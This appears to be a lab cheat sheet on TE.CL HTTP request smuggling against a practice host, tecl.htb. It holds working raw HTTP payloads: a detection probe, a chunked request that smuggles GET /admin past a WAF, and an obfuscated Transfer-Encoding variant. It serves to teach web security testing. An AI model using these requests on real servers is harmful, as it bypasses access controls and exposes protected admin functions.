# TE.CL

Front-end uses `Transfer-Encoding` (so chunk sizes must be valid), back-end uses `Content-Length` (reads only CL bytes, treats the rest as a new request). Chunk arithmetic is where this goes wrong.

---

## Chunk framing (the rule everyone breaks)

```
<hex-size>\r\n
<exactly hex-size bytes>\r\n   # trailing CRLF = terminator, NOT counted
0\r\n
\r\n
```

Sizes are **hex**. There must be **exactly one** CRLF between the data and the next size line; any extra CRLF (e.g. a blank line before `0`) has to be counted as data instead. Wrong size or a stray blank line -> front-end `400 Malformed chunked body`. Size the chunk by selecting the bytes in Burp's **Inspector** and reading `NN (0xNN)` - never by hand.

---

## Detection

```http
POST / HTTP/1.1
Host: tecl.htb
Content-Length: 3
Transfer-Encoding: chunked

5
HELLO
0

```
```http
GET / HTTP/1.1
Host: tecl.htb
```

CL `3` covers only `5\r\n`; `HELLO\r\n0\r\n\r\n` starts the next request -> probe returns **400** (`Invalid HTTP request line: 'HELLO'`), responses swapped.

---

## Exploitation - WAF bypass

WAF allows `/404` but blocks `/admin`; smuggle `/admin` inside a chunk so it only sees two `/404` requests:

```http
GET /404 HTTP/1.1
Host: tecl.htb
Content-Length: 4
Transfer-Encoding: chunked

27
GET /admin HTTP/1.1
Host: tecl.htb

0

```

Trigger with `GET /404`. CL `4` consumes `27\r\n`; chunk `27` (hex) = 39 = `GET /admin HTTP/1.1\r\n` (21) + `Host: tecl.htb\r\n` (16) + `\r\n` (2). Request 1 -> 404, request 2 -> admin panel.

Obfuscated-TE variant (if the back-end ignores an invalid TE and uses CL while the front-end substring-matches `chunked`): swap `Transfer-Encoding: chunked` for `Transfer-Encoding: asdchunked`. Note `asdchunked` still *contains* `chunked`, so it doesn't hide TE from a substring matcher - to fool the front-end itself use a tab/space/dupe variant ([te-te.md](te-te.md)).

---

## Pitfalls

Forgot to disable **Update Content-Length**; not on a single connection; wrong chunk size; missing trailing `\r\n` after the smuggled request, or an extra blank line before `0`.
